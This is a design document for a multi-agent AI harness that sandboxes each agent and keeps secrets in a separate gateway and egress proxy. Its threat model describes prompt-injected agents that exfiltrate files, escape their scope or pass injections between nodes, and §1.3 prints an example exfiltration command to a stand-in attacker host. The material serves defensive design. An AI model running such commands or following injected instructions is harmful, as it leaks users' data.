# Semagentic Harness — Architecture

*Multi-agent harness where every agent is inside a trusted boundary with its own
workspace, access, and granted capabilities. Deployable locally or on a host the
user controls.*
{: .subtitle }

**Scope:** one user's own installation, running with that user's own credentials, on
their laptop or on a host they control. Each user runs **many agents**, arranged into
workflows, and each workflow is served as a project of its own (§1.8). Each agent has its own role and its own scoped access to the user's data.
Work reaches a workflow from the browser editor or from a chat service such as
Telegram. A hosted multi-customer service is out of scope (§9.2).

**How this document relates to the others.** This is the design: the reasoning, the
boundaries, and the rules that keep them. [designs.md](designs.md) describes each
mechanism as built, in more detail. [relay.md](relay.md) covers chat channels and the
relay in depth. [memory.md](memory.md) covers per-user memory in depth. Where this
document describes something the code does not do yet, it says *not built*, and §9.1
lists every such piece in one place.

---

## Contents

- [1. The one idea](#1-the-one-idea)
    - [1.1 Who we are defending against](#11-who-we-are-defending-against)
    - [1.2 Two classes of tool](#12-two-classes-of-tool)
    - [1.3 Two enforcers, two questions](#13-two-enforcers-two-questions)
    - [1.4 Three boundaries, three guarantees](#14-three-boundaries-three-guarantees)
    - [1.5 The agent is the unit of capability](#15-the-agent-is-the-unit-of-capability)
    - [1.6 Collaboration without shared trust](#16-collaboration-without-shared-trust)
    - [1.7 Channels: the outside world as an input](#17-channels-the-outside-world-as-an-input)
    - [1.8 The project is the unit of deployment](#18-the-project-is-the-unit-of-deployment)
    - [1.9 Scheduled work runs beside the conversations](#19-scheduled-work-runs-beside-the-conversations)
    - [1.10 Per-user memory stays on the interactive boundary](#110-per-user-memory-stays-on-the-interactive-boundary)
- [2. Components](#2-components)
    - [2.1 What each process holds](#21-what-each-process-holds)
    - [2.2 `WorkspacePath` is a guardrail, not a sandbox](#22-workspacepath-is-a-guardrail-not-a-sandbox)
- [3. Process topology](#3-process-topology)
    - [3.1 Process roles](#31-process-roles)
    - [3.2 Local mode — the default](#32-local-mode--the-default)
    - [3.3 Remote mode — same install, different host](#33-remote-mode--same-install-different-host)
    - [3.4 Process lifetimes](#34-process-lifetimes)
    - [3.5 A node run's lifetime](#35-a-node-runs-lifetime)
    - [3.6 When the orderly path doesn't happen](#36-when-the-orderly-path-doesnt-happen)
- [4. Key management](#4-key-management)
    - [4.1 The rules](#41-the-rules)
    - [4.2 Secret classes](#42-secret-classes)
    - [4.3 The sandbox environment — complete list](#43-the-sandbox-environment--complete-list)
    - [4.4 LLM keys: inject at the gateway](#44-llm-keys-inject-at-the-gateway)
    - [4.5 SaaS credentials: mint, don't mount](#45-saas-credentials-mint-dont-mount)
- [5. Local vs remote: what actually differs](#5-local-vs-remote-what-actually-differs)
    - [5.1 Code](#51-code)
    - [5.2 Who owns liveness](#52-who-owns-liveness)
    - [5.3 Deployment requirements](#53-deployment-requirements)
- [6. Packaging and distribution](#6-packaging-and-distribution)
    - [6.1 Two images, three container roles](#61-two-images-three-container-roles)
    - [6.2 Do not require Docker Desktop](#62-do-not-require-docker-desktop)
    - [6.3 Isolation quality varies by host](#63-isolation-quality-varies-by-host)
    - [6.4 Versioning](#64-versioning)
    - [6.5 Support without observability](#65-support-without-observability)
- [7. Mechanisms in outline](#7-mechanisms-in-outline)
    - [7.1 The workflow document — authored by users](#71-the-workflow-document--authored-by-users)
    - [7.2 Supervisor — starting a node run](#72-supervisor--starting-a-node-run)
    - [7.3 Backend — the container launch](#73-backend--the-container-launch)
    - [7.4 Agent runtime — dispatching a tool call](#74-agent-runtime--dispatching-a-tool-call)
    - [7.5 Tool gateway](#75-tool-gateway)
    - [7.6 Egress proxy — configuration only](#76-egress-proxy--configuration-only)
    - [7.7 Images in a conversation](#77-images-in-a-conversation)
    - [7.8 Per-user memory](#78-per-user-memory)
- [8. Testing the boundaries](#8-testing-the-boundaries)
    - [8.1 Testing strategy](#81-testing-strategy)
    - [8.2 The security suite](#82-the-security-suite)
- [9. What the design leaves open](#9-what-the-design-leaves-open)
    - [9.1 Designed, not built](#91-designed-not-built)
    - [9.2 Deliberately out of scope](#92-deliberately-out-of-scope)

---

## 1. The one idea

An agent harness runs code that a model chose. The model can steer `Bash`. `Bash` is
a subprocess. A subprocess can read its parent's environment, the user's files, and
anything the machine can reach over the network. If the agent loop, the tools and the
API keys share one process, there is no boundary anywhere, and every guarantee is
advisory.

So the system is split into separate processes, behind three different kinds of
boundary. Each piece is placed by a single rule:

> **Anything the model can influence goes inside the sandbox.
> Anything that holds a secret or enforces policy goes outside.**

Assembling a prompt and streaming tokens is not privileged, so the agent loop and the
provider adapters run inside. Spending a credential, reaching outside the workspace,
and deciding what runs next are privileged. The credentialed tools, every secret and
the scheduler therefore run outside.

![Figure 1](diagrams/03-process-boundaries.svg)

*Figure 1 — A project with built-in chat hosting and two active task sandboxes.
The proxy, chat server and each task run in separate containers.*
{: .caption }

### 1.1 Who we are defending against

There is exactly one tenant per installation: the user who installed it. Their agents
do not share a runtime with anyone else's, and their credentials never reach anyone
else's infrastructure. So the adversary is **not another customer**. It is the agent
itself, behaving badly on its owner's machine with its owner's credentials. It gets
there through prompt injection — in a web page it fetched, a repo it cloned, a
document it read, or a chat message from a stranger — or simply through a confident
mistake.

This matters because **the user wants the agent in their files.** Reading and writing
the user's work is the product, not a risk to be eliminated. The job is not to prevent
file access. It is to bound it, make it reversible, and stop the contents leaving.

| Failure mode | What it looks like | Control |
|---|---|---|
| **Scope creep** | agent reads `~/.ssh`, `~/Documents`, or a project it was never pointed at | the sandbox mounts **only** that node's own folders (§1.5, §7.3) |
| **Exfiltration** | agent reads files it *is* allowed to read, then POSTs them somewhere | the sandbox's only route out is the egress proxy and its allowlist (§1.3, §7.6) |
| **Destructive writes** | agent overwrites or deletes work while doing what it was asked | approval on mutations **plus** a reversible workspace (§9.1) |
| **Lateral reach** | the research agent pivots into the bookkeeper's folder, credentials or session | one sandbox, one network and one session per node (§1.5); separate projects for workflows that should share nothing (§1.8) |
| **Hostile input** | a stranger messages the workflow's chat bot and tries to drive it | admission in root, and channel bytes decoded only in the relay (§1.7) |

Lateral reach exists because one user runs several agents (§1.5). They all belong to
the same person, so this is not about malice between them. It is blast-radius
containment. If a web page injects the research agent, the damage should stop at that
agent's grants.

Destructive writes deserve emphasis because "deny writes" is not an available answer.
The user asked for writes. The answer is to make every write **reviewable and
revertible**: keep the workspace under a snapshot or a git-backed overlay, so each
agent turn is a diff the user can inspect and roll back. That turns a destructive
mistake from a disaster into an annoyance, which is the realistic goal. Approval on
mutations is built. The reversible workspace is not.

Hostile input arrives with chat channels. Only the user's own machine can reach the
browser editor. Anyone who finds a chat bot can message it. Such a message is
untrusted twice over: an attacker chose its bytes, and an attacker chose its meaning.
The bytes are handled by where they are parsed (§1.7). The meaning is handled like any
other prompt injection: by limiting what the node that reads it is allowed to do.

### 1.2 Two classes of tool

The tools do **not** all live in one place. Sorting them by class is the decision that
makes the rest of the design fall into place.

| Class | Tools | Runs | Why |
|---|---|---|---|
| **Workspace** | `Read` `Write` `Edit` `Ls` `Glob` `Grep` `Bash` `TodoWrite` `Emit` | **inside** the sandbox | act only on the node's own mounted folders and need no credential. The sandbox boundary is what contains them |
| **Credentialed** | `WebSearch` `WebFetch` `DocumentSearch`, user memory tools (`MemorySearch` `MemorySave` `MemoryForget` `MemoryUpdateProfile`), and every future SaaS tool | **outside**, in the tool gateway | spend a secret, or reach data beyond the workspace |

`Bash` staying inside is not a concession. It is the point. The agent needs a real
shell in its workspace. Running it in the gateway would mean the *gateway* executes
model-authored shell commands, which is strictly worse. Confine it with the sandbox,
not with an RPC.

The model call follows the same rule. The provider adapters run inside, because
shaping a request is not privileged. The API key stays outside, because spending it
is. So an adapter builds its request and hands it to the gateway, which attaches the
key and sends it (§4.4).

`DocumentSearch` is outside for the same reason, although what it searches is the
node's own sources. A source folder can be indexed, and an index built with an
embedding model embeds each query before it searches. That request spends a key. So
the gateway answers the search. The documents and indexes stay on the host.
The node receives passages with their document paths and line ranges for citation.

Per-user memory tools (`MemorySearch`, `MemorySave`, `MemoryForget`,
`MemoryUpdateProfile`) are outside for the same reason (§1.10, §7.8). Each user's
memory is a folder on the host, outside every container mount. A search spends an
embedding key when the memory has an embedding model. The gateway confines each call
to one user's folder and enforces the size caps.

The rule is carried by imports, not by discipline. `semagentic.runtime` imports
nothing that reads a secret. The runtime image is built from a list of files that
leaves out the gateway and `secrets.py`. The code that reads the keychain is not
inside the sandbox to be reached.

### 1.3 Two enforcers, two questions

This is why the tool gateway and the egress proxy are separate things rather than one
thing. They catch different events, and neither can catch the other's.

| | Tool gateway | Egress proxy |
|---|---|---|
| Question | *may I use this capability?* | *may this leave?* |
| Sees | requests the agent chose to make | every connection the sandbox opens |
| Example | `WebSearch("Q3 revenue")` — checks the session, spends the search key, returns text | `Bash: curl -X POST evil.com -d @notes.txt` — destination not on the allowlist, refused |
| Blind to | anything the agent does without asking | intent — it sees a destination, not a purpose |

The `curl` example never reaches the gateway. `Bash` runs inside the sandbox, so that
request is not a tool call. It is just a process opening a socket, and the proxy is
the only thing in front of it. Equally, the proxy cannot tell an authorised read from
an unauthorised one. Both are HTTPS to an allowlisted host.

> The gateway controls what the agent can **ask for**.
> The proxy controls what can **leave**.

A well-behaved agent only ever meets the gateway. A prompt-injected one stops asking
and starts opening sockets. That is when the proxy is the only thing left.

The proxy is the sandbox's only route anywhere, the gateway included. A sandbox's
network has no route off it, so the runtime reaches the gateway with a `CONNECT`
through the proxy. The gateway's own outbound calls go through the proxy too, under
the identity of the node that asked for them. So the proxy's access log is a complete
record of what each node did on the network, with the tool channel and the model
calls included.

### 1.4 Three boundaries, three guarantees

| Boundary | Mechanism | What it buys | Cost |
|---|---|---|---|
| **Process** | separate PID and address space; no secret-reading code in the runtime | the agent cannot read the gateway's memory or environment → **the user's keys are safe** | ~none |
| **Sandbox** | container namespaces (runc), or a kernel boundary (gVisor, Kata) if wanted | the agent cannot leave its mounted folders, read the rest of the disk, reach another sandbox, or touch host processes | moderate |
| **Machine** | network | the same install can run on a remote host | deployment work |

**Most of the security win is at the process boundary, not the container.** Keeping
the keys in another process, and the code that reads them out of the runtime, is what
puts them beyond `Bash`. The container adds filesystem and network scope on top. The
two are independent layers, and the cheaper one buys more. One caveat: a process
boundary on its own needs a separate uid as well, because a process can read the
environment of another process with the same uid through `/proc`. The shipped runtime
is in a container, which cannot see host processes at all.

**Kernel-level isolation is optional here.** gVisor and Firecracker exist to defend
one customer from another. With one tenant per install, an ordinary container is a
defensible boundary between the user and their own agent. The isolation runtime
should be configurable, so a security-conscious user can turn on gVisor, but nested
virtualization must not become a deployment requirement (§5.3).

### 1.5 The agent is the unit of capability

A user does not deploy *an* agent. They deploy several — a research analyst, a code
reviewer, a bookkeeper. Each has its own role and responsibility, and each needs a
different slice of their data and a different set of powers. The bookkeeper has no
business in the code repo. The code reviewer has no business with the bank
statements.

Agents are arranged into a **workflow**: a graph whose nodes are agents (or Python
functions), joined by named edges. **The grant boundary is the node, not the
install.** Everything the boundaries in §1.4 enforce is set per node:

| Capability | Declared in `workflow.yaml` | Enforced by |
|---|---|---|
| Which folders | the node's name for its workspace and optional Code bundle, plus the tasks whose published files it reads (§1.9) | bind mounts on that node's sandbox, chosen by the supervisor (§7.3) |
| Which sources it may search | the node's `sources`: each entry with an `index` | the gateway, from the session's grant. Root names each index file from the node's name (§7.5) |
| Which tools | the node's `allowed_tools` | the runtime's registry and dispatch, and the gateway again for every tool it serves (§7.4) |
| Which destinations | the workflow's `egress_allowlist`, on top of a curated provider baseline | the managed proxy, or the organisation's proxy when one is configured (§7.6) |
| Which other nodes it talks to | `edges` | the supervisor, which carries every message (§1.6) |
| Which of the user's accounts it may spend | *not built* | the gateway, keyed on node identity (§4.5) |
| How much CPU, memory, wall-clock | *not built* | container limits |

Three things make this real rather than aspirational:

1. **One sandbox per node.** Two nodes running at once are two containers, not two
   threads. Each carries only its own mounts.
2. **Sandboxes must not reach each other.** Docker's `--internal` blocks the route to
   the internet, but containers on the same bridge can still talk to one another. So
   each node run gets its own internal network, and the proxy is the only other member.
   This is easy to miss, and missing it quietly undoes per-node scoping.
3. **The gateway knows which node is calling.** Each node run is registered with its
   own session id and token, so two nodes are two callers the gateway can tell apart.
   The user may hold one Google account while granting the research agent read-only
   Drive and the assistant send-mail. The gateway must be able to tell them apart.
   Today it checks *which* session is calling, and refuses a tool that session's node
   was not granted (§7.4). Deciding which of the user's accounts each session may spend
   is not built (§9.1).

**The supervisor chooses the folder.** A node's workspace is a folder the supervisor
creates and names after the node. Neither a client payload nor the directory the user
started in can move it. A client that could name the folder could name any folder,
which would make the mount a suggestion. Because every node has a folder of its own,
two nodes never share a mount by accident.

**A workflow names a node's sources, and never their paths.** A node's sources are
the folder `docs/<node>/` on the host. The workflow lists each folder under it
that the node needs, by name. The path follows from the two names. So a workflow file
cannot point a node at any other folder, and the list means the same in every project.
A source reaches a node as a copy: the author uploads the files into that node's own
folder, and two nodes that need the same files each hold their own. A node's data is
scoped the way its workspace is.

**A worked example.** The `gameday` workflow answers questions about NFL games over
Telegram. It has two nodes:

- `operator` faces the chat. It is the interactive node, so strangers' messages reach
  it. Its only tool is `Emit`.
- `expert` does the research with `WebSearch` and `WebFetch`. It never receives a chat
  message directly — only what `operator` sends it.

The node that reads hostile input holds no capability worth hijacking. The node with
web access reads only what another node chose to send it. This is not a complete
defence — §1.6 explains why — but it is the shape that per-node grants make cheap.

### 1.6 Collaboration without shared trust

Agents need to work together. This is the feature that makes "multi-agent" mean
something. It is also the shortest path to undoing everything above.

In the common frameworks, multi-agent means several prompts sharing one process, one
memory space, one set of credentials and one filesystem. An agent poisoned by a
document it read can corrupt its collaborators directly. Here, collaborators are
separate sandboxes, and what passes between them is **data, not authority**.

The mechanism is the workflow edge. A node sends a message by writing it into its own
outbox. The supervisor reads that outbox and copies the message into the next node's
inbox. The supervisor is the only process that ever holds two workspaces.

**A worked example.** A `concierge` node answers tenants over chat. It needs a balance
that lives in a ledger. The `bookkeeper` node has the searchable ledger index.
The workflow joins them with an `ask` edge and an `answer` edge.

![Figure 3](diagrams/04-edges.svg)

*Figure 3 — One question along an edge, end to end. Authority stops at the
supervisor; information does not.*
{: .caption }

1. The concierge calls `Emit("ask", "what does unit 4B owe?")`. The envelope lands in
   the concierge's own outbox.
2. The supervisor copies it into a queue outside every mount, then into the
   bookkeeper's inbox when the bookkeeper takes its turn. Nothing about the sender travels with
   it except the message and the port it arrived on.
3. The bookkeeper searches its ledger index with `DocumentSearch` and receives
   the matching passages from the gateway.
4. It emits the figure on `answer`.
5. The supervisor delivers the figure into the concierge's inbox.

At no point do the two sandboxes touch. The dashed path along the bottom of Figure 3
is blocked by the per-node network isolation from §1.5. That is precisely why a "just
let them open a socket to each other" shortcut would dismantle this.

**Four rules the design must not violate:**

1. **A path between nodes is declared.** An edge exists because the author drew it in
   the workflow. Without one, a node cannot address another.
2. **Each node runs in its own sandbox under its own grants.** Never in the sender's
   container, never with the sender's mounts.
3. **Neither end inherits the other's scope.** Asking the bookkeeper a question does
   not give the concierge the ledger, and answering it does not give the bookkeeper
   the concierge's chat.
4. **Every message is carried by a process outside both sandboxes.** For an edge that
   is the supervisor, so every message is scheduled, attributed and logged. There is no
   direct sandbox-to-sandbox path (§1.5, rule 2). The network isolation that makes this
   possible is exactly what a "just let them talk" shortcut would remove.

**The hard problem, stated honestly.** Rules 1–4 stop *privilege* crossing the
boundary, but not *information*. Look at step 5 again. The concierge now holds a number
that came out of a file it is not permitted to open. It did not gain access to the
ledger. It gained a fact from the ledger, which for many purposes is the part that
mattered. Ask enough questions and an edge becomes a read primitive for a folder the
node was never granted.

That is the confused-deputy problem. It is inherent to collaboration rather than a bug
to be fixed, and no arrangement of rules 1–4 removes it.

**It runs in both directions.** Information flows downstream along an edge, and so
does injection. A stranger's message reaches the concierge. Whatever the concierge
emits on `ask` reaches the bookkeeper. A message written to be passed on is therefore
hostile input for every node downstream of the one that read it. In the `gameday`
example, the expert reads only what the operator sends it — but a stranger can shape
what the operator sends. The expert's egress allowlist is what bounds where that can
lead.

The available responses are:

- treat an edge as an explicit, user-visible statement that information flows from
  one node to the other — the honest default, and what the editor does: edges are
  drawn, never inferred
- constrain what may cross an edge (a number, a boolean, a summary) rather than
  arbitrary content — *not built*
- require approval the first time a message crosses a given edge — *not built*

**Files cross as data too.** An image a node makes travels with its message the same
way, carried by the supervisor and never fetched by the consumer. §7.7 describes how,
and how one image is stored once however many edges it crosses.

**Events and published files are a second declared path.** A task publishes files
and raises an event when it does, and the tasks that listen to that event are woken
in every chat and read the files (§1.9). That is information flowing from one node to
another without an edge, so it is declared on both ends the way an edge is: the
source lists the event in its `raises`, and the listener names it, as
`<task>:<event>`, in its `listens_to`. The listener gets only the folders of the
tasks whose `publish` it listens to, read-only. What was published came from model
output in a pass that may have read the open web or a stranger's message. It is
hostile input for every node that reads it, exactly as a message on an edge is.

Choose deliberately, because the user's mental model will otherwise be "these agents
are isolated", which an edge quietly makes untrue.

**Dynamic delegation** — a node choosing at run time which other agent to ask — is not
built. If it is, it follows the same four rules: `delegate:<node>` as a declared grant,
a process outside both sandboxes carrying every message, cycle detection for
`A → B → A`, and a budget across the chain so one request cannot fan out into a
hundred sandboxes. The cost of designing it in now is a reserved keyword. The cost of
retrofitting it later is that the first delegation becomes the first privilege
escalation.

### 1.7 Channels: the outside world as an input

A workflow has exactly one opening onto the outside world: its interactive node's
`input` and `output` ports. The names are channel-neutral on purpose. A prompt typed
in the browser and a chat message arrive on the same port as the same envelope. The
node cannot tell which one it got, and nothing in the runtime depends on knowing. A
schedule does not arrive on this port. It starts a task that has no counterpart at
all (§1.9). Nor does an event: it is a turn given to each listener directly,
whatever port it has (§1.9).

A **channel** is one chat service, such as Telegram. The **relay** is the process that
runs the channel plugins. It holds each channel's connection, decodes what arrives,
announces it to root, and sends replies back out. [relay.md](relay.md) describes it in
full. Five decisions in it are architectural.

**The relay is a process of its own.** It cannot live in either process that already
exists:

- **Not in the gateway.** The gateway is a responder. It holds every model and tool
  key, and it only answers what is sent to it. A channel is the opposite: it initiates,
  it holds long-lived connections to a third party, and it decodes bytes an attacker
  chose. Putting it in the gateway would parse hostile input in the address space that
  holds the keychain.
- **Not in root or a supervisor.** Those processes run Docker and own every workspace.
  They do parse browser frames, but not bytes an attacker chose: a browser frame comes
  over loopback, from a page root served, past a token and an origin check (§3.2). A
  chat message can be written by anyone who finds the bot. In Python the realistic
  failure is not memory corruption. It is a wrong type raising inside a thread, an
  unbounded allocation, or a path built from a platform-supplied id. In the relay that
  costs one channel. In a process that runs Docker it costs far more.

**Transport and policy are split.** The relay does transport: the poll loop, the HTTP
calls, decoding provider JSON, bounding field sizes, reconnecting and backing off.
Root does policy: whether a sender may speak, which workflow a message feeds, and how
an output becomes a reply. If the relay ever needs to know about a workflow, a node, a
session or an approval, the boundary has slipped.

**The relay initiates connections.** It polls Telegram and external chat servers,
and opens connections to Slack and Discord. These channels work behind NAT without
opening a public port. With built-in chat hosting the relay polls a private Unix
socket in the chat server container.

**External channels have separate proxy identities.** The relay reads their tokens
from the keychain. It reaches Telegram as `relay/telegram`, which is allowed only
Telegram's hosts. The built-in chat connection needs no egress grant. The gateway
never carries channel traffic (§4.2).

**Admission belongs to root.** A sender may drive a workflow only if their id is on the
channel's `allow_from` list. The ordinary way onto that list is an invite code: a
hashed, expiring, limited-use grant the operator hands out. Root also drops redelivered
messages, because chat services redeliver after a reconnect as ordinary behaviour.

A chat and a browser are **one path, reached two ways.** Both become a message
submitted to root's conversation registry. From there the supervisor, the graph runner,
the sandbox and the gateway are the same code. The relay adds a door, not a path.

**A web chat is a channel too.** A visitor can send messages in a browser and
receive replies with text and images. The [chat server](chat-server.md#built-in-hosting) can
run in its own container on the Semagentic host or on the operator's website.
In built-in mode the host forwards a loopback port to the visitor socket.
The operator can share the visitor page over HTTPS. The editor and the private
relay socket remain separate. Both hosting modes enforce channel admission.
Visitors cannot approve tools or change the workflow.

### 1.8 The project is the unit of deployment

A workflow lives in a **project**: a folder the user chose. It holds the workflow, the
files its nodes run, the project's settings, and the state that running it produces.
`semagentic init` makes a folder a project, and `semagentic serve` runs one. One user
can serve any number of projects on one machine at the same time.

Each served project runs its own root, gateway and relay. It gets a managed
egress proxy by default and a chat server when built-in hosting is active.

| | Scoped by | What it buys |
|---|---|---|
| Keychain store | the project's instance id | a key stored for one project cannot be spent by another; rotating or clearing keys in one leaves the others alone |
| Gateway and relay | one of each per served project | a project's nodes and channels reach only the keys in that project's store |
| Egress proxy and allowlist | a container, networks and a host port named by the instance id | one project's allowlist never widens or narrows another's |
| Built-in chat server | one optional container per running workflow | visitors share the project's chat service and its private database |
| Docker objects | the `semagentic.instance` label | cleanup after a crash removes only this project's containers and networks |

So **the project is the boundary between workflows that should not share trust.**
Inside one workflow, nodes are kept apart by sandboxes, and grants are per node (§1.5).
Between workflows the separation is coarser and simpler. A public Telegram bot and a
private bookkeeping workflow go in two projects, and then share only the code, the
container images and the OS user. This is the cheapest way to keep a stranger's
message away from a key it has no business near: the bot's project never held that
key.

**Identity.** `init` writes an instance id into the project: a slug of the folder name
plus random hex. A folder name alone is not unique, since two users on one Docker daemon
can both call a folder `gameday`. Every name outside the folder is scoped by the id. A
reset keeps it, and so does moving the folder, because the project's keychain store is
named by it.

**One server per project.** Two servers of one project would share its id, and with it
every Docker name. The second would remove the first one's proxy and networks. A lock
in the project's state folder refuses the second.

**Configuration and state are kept apart.** The top of the project holds what
configures it: `workflow.yaml`, `docs/`, `code/` and `system/`. These can be versioned with
the project. `.semagentic/` holds what running it produces, and git ignores it. A reset
deletes both and leaves the project as `init` makes one: an empty workflow, no settings
and no state. It keeps the project's identity, and any file in the folder that
semagentic did not create. The keychain store is outside the folder entirely, so a
reset does not reach it: a project is the user's to copy, zip and push, and its keys
should not travel with it.

**A search index is state.** It is built from a source folder and kept in
`.semagentic/`, so it does not travel with the project. A copy of the project builds
its indexes again.

**A workflow can arrive without its sources.** `workflow.yaml` can be sent on its own,
and it lists each node's sources without holding their files. A listed source with no
files is a problem of the workflow, and so is one the node searches whose index has not
been built. Root reports both and refuses to start the workflow. The editor marks the
node until the operator has uploaded the files and built the index, as it marks an MCP
server that is waiting for review. Starting anyway would run a node without what its
author gave it, and nothing in its answers would say so.

**The limit.** Projects belong to the same OS user. A keychain file is protected by its
passphrase, not by file permissions, so one project's processes could open another's
store if they knew that passphrase. Every project also uses the same Docker daemon,
which is root-equivalent (§3.4). Projects separate the workflows of one user. They are
not a boundary between users. For that, run each project as its own OS user.

### 1.9 Scheduled work runs beside the conversations

Some work has nobody waiting for it. A workflow that answers users on Discord may
also need research refreshed every six hours. The research must not run once per
conversation, and it must not wait for someone to ask. So a schedule belongs to a
task, not to the workflow, and the work it starts runs apart from every
conversation.

**A schedule starts a chain.** The task a schedule is written under, and every task
joined to it by edges in either direction, form that schedule's chain. Every other
task serves conversations. The two parts share no edge: an edge between them would
make them one chain. Each time it comes due, the schedule runs the chain once, however many conversations
are open, and when none are.

**Nothing crosses between a chain and a conversation on an edge.** An edge from a
chain into a conversation would have to pick a conversation, and there may be five
or none. An edge the other way would let strangers' messages steer the shared
background work. So both directions are refused when the workflow is checked. What
crosses instead is what a chain publishes, and the event it raises when it does,
which gives each listener a turn in every chat. Both are declared by the author on
both ends, unlike an edge that would wake a chat task as a side effect of being
drawn.

**A chain runs with nobody there.** Root checks four things before any chain runs:

- No edge leads into the scheduled task. A run hands it the schedule's text and
  nothing else.
- No task in the chain is interactive. A chain has no counterpart.
- A chain has one scheduled task. Each run starts fresh, so a task waiting on
  two scheduled tasks would wait in every run for the one whose schedule did not
  come due.
- Every task in the chain runs in `auto`. A tool call waiting for approval would
  wait for nobody.

**Root starts a supervisor for each scheduled run.** The run is a conversation with no
counterpart: root gives it a folder of its own and a child supervisor, and ends it
when its pass ends. The supervisor runs only the chain. Its tasks start with empty
workspaces and no conversation history, like any new conversation's. One run of a chain goes at a
time, and runs of two different chains may overlap.

**Any task may publish, and root owns publishing.** A task whose `publishes` is on
publishes files, whether it runs in a chain or in a conversation. What it publishes
serves every conversation, and a supervisor works for exactly one conversation or
run, so no supervisor can own it. Deciding what every conversation sees is policy,
so it sits outside the sandboxes with the rest of root's decisions. Root does not
drive the sandboxes to do this. The process that holds Docker access never parses
model output (§3.4), so root only prepares folders and copies them. A pass is the
work one message starts: a chat message, a scheduled run, or an event.

- Before its supervisor starts, root gives each publishing task a folder to publish
  in, inside that conversation's or run's own folder. It starts as a copy of the
  latest version, which is how a task keeps what it found from one pass to the
  next. Each conversation has its own, because several may run the task at once.
- After a pass, root publishes every task's folder if every task succeeded and the
  folder changed, and none of them if any failed. A failed pass's folders go back
  to the latest version. A conversation never sees one task's new version beside
  another's from an earlier pass, and a pass that changed nothing publishes
  nothing.
- Root copies a folder only while no sandbox of that pass is working: after a
  chain's sandboxes have stopped, or between a conversation's passes. A
  conversation's sandboxes keep running between passes with the folder mounted,
  so it is copied from and refilled in place, never moved.
- Versions go out one at a time. Two conversations that publish one task each put
  out a whole version, and the later replaces the earlier. Before each pass a
  conversation's folder is brought up to the latest version, but two passes that
  overlap lose the earlier one's changes. A chain never overlaps itself, so work
  that gathers on its own belongs in one.
- A version goes out whole. Readers mount the task's published folder, which holds
  one folder per version and a link to the newest. Root switches the link
  atomically, and a sandbox that is already running sees the new version through
  the mount it has.
- Root follows no link a task left in what it wrote, for the reason in §2.2.

**An action raises an event, and the event is declared apart from the action.**
Publishing is an action: root carries it out for the task. `publish` is the event it
causes, raised when the task has run in a pass that succeeded, whether or not its
files changed. A listener therefore hears of every run, and never has to infer a
run from a version that did not change. The event is
specific to its action and is named by it, and it can be declared only while its
action is on. A task declares the events it raises in `raises`, so whether it
publishes and whether anyone may hear about it are said separately. The events
there are form one list, each with the action that raises it. A second event is a
new entry in that list and a new place that raises it; listening to it and
delivering it work the same as for `publish`.

**A task listens to an event by name.** A `listens_to` entry is `<task>:<event>`,
such as `scout:publish`. It must name an event that task raises. It may not name the
task's own event, nor one from its own chain, which for `publish` would hand it the
last run's version while the run that replaces it is going. Listening to a task's
`publish` is also the grant to read that task's files (§1.6). Each message the
listener is given says when each folder was last published, so it can tell whether
what it read earlier is still the latest.

**Root raises events, and delivers each to its listeners in every chat.** Raising
and delivering are separate. After a pass that succeeded, root raises `publish` for
each publishing task that ran in it, changed or not. A failed pass raises nothing.
Delivering an event is the same whatever the
event: an event its task does not declare reaches nobody. Otherwise each
conversation task listening to it gets a turn of its own in every chat of the
workflow's input: on a chat service, every chat the bot has admitted a message
from; in the browser, its most recently active conversation. The listener is told
which event, which task raised it, and when, and what it says goes to that chat.
Its turn becomes part of that chat's conversation, so a reply to it carries on as
any conversation does. Root keeps the list of chats apart from the conversations,
which are frozen, ended and deleted on their own schedule, and an event starts a
conversation for a chat that has none.

Three rules keep this bounded:

- Only conversation tasks are woken. A listening task in a chain runs only when its
  own schedule comes due.
- A chat joins the list only through admission (§1.7), so an event reaches only
  people the workflow already answers.
- A pass that an event started publishes but raises no events, so two tasks that
  listen to each other cannot keep waking each other.

### 1.10 Per-user memory stays on the interactive boundary

A conversation's workspace and its conversation history end when the conversation
ends. Some workflows served through the **Chat server** channel also need to remember
a returning visitor across conversations. A health triage workflow tracks symptoms
and follow-ups. A scheduling assistant tracks meetings and availability. Each project
serves one workflow (§1.8), so this memory is per user and per workflow.
[memory.md](memory.md) describes it in full.

Seven rules keep per-user memory inside Semagentic's boundaries:

- **Chat server only, off until the operator turns it on.** Memory is available only
  on the Chat server channel. The interactive task's **Agent** tab has the switch,
  which is off by default. The browser's Chat channel, other messaging apps, group chats and
  scheduled chains never get it. Opening someone else's `workflow.yaml` never turns
  it on. A project file carries the switch with the rest of the channel's settings,
  because it restores a whole project.
- **Identity from a verified sign-in.** The built-in server verifies a one-time link
  issued by the operator. An externally hosted server checks a signed note from the
  store. Anonymous visitors chat without memory. Root maps each account to an
  opaque user id. No sandbox sees the account or the email address.
- **One identity per chat.** A chat keeps the identity it started with. When the
  login changes, the chat service starts a new chat, and root refuses a message that
  names a different identity. One person's memory never shows up in a chat that
  another person continues.
- **Interactive node only.** A Chat server workflow has one interactive node
  (`can_interact: true`). Only that node gets memory tools in a conversation. Worker
  nodes (`can_interact: false`) run in their own sandboxes on their own internal
  networks, with no memory tools, no memory mount and no user identity. As with any
  edge (§1.6), the infrastructure stops direct access. Keeping private details off
  outbound edges is the interactive node's discipline.
- **Channel, not claim.** Root binds each conversation's user id to its child
  supervisor on root's side of the pipe. Neither a supervisor nor an agent container
  can name a user id or a path to reach another user's memory.
- **Authored schema, host-owned state.** The author says what to remember on the
  interactive task's **Memory** tab. It is saved in `workflow.yaml`, separate from the
  task's system prompt, and a memory-enabled Chat server does not start without it.
  What is remembered lives on the host under `.semagentic/memory/<user_id>/` as
  Markdown files an operator can read: one profile, and one file per fact. It is kept
  by user rather than by task, so changing the interactive node never orphans it. A
  forgotten fact's file is deleted. User data never travels in an export, and a
  project reset clears it.
- **Compaction runs separately for each user.** On the schedule set in the
  interactive task's **Memory** tab, compaction updates profiles and rebuilds
  search indexes for users whose saved facts have changed.
  Root starts one supervisor per user, as it does for a scheduled run (§1.9), so the
  process that holds Docker access still never reads model output (§3.4). The compaction
  task holds only that user's memory tools: no `Emit`, no edges, no `PublishFiles`,
  and no web, shell or MCP tools. Its supervisor ends before the next user's starts,
  so an injection in one user's memory cannot reach another's. Compaction skips users with
  open conversations.

---

## 2. Components

### 2.1 What each process holds

| Process | Package | How many | Holds | Never holds |
|---|---|---|---|---|
| Browser client | `semagentic.web` | one per open tab | the workflow being edited; approval and passphrase prompts | a long-lived credential; Docker access |
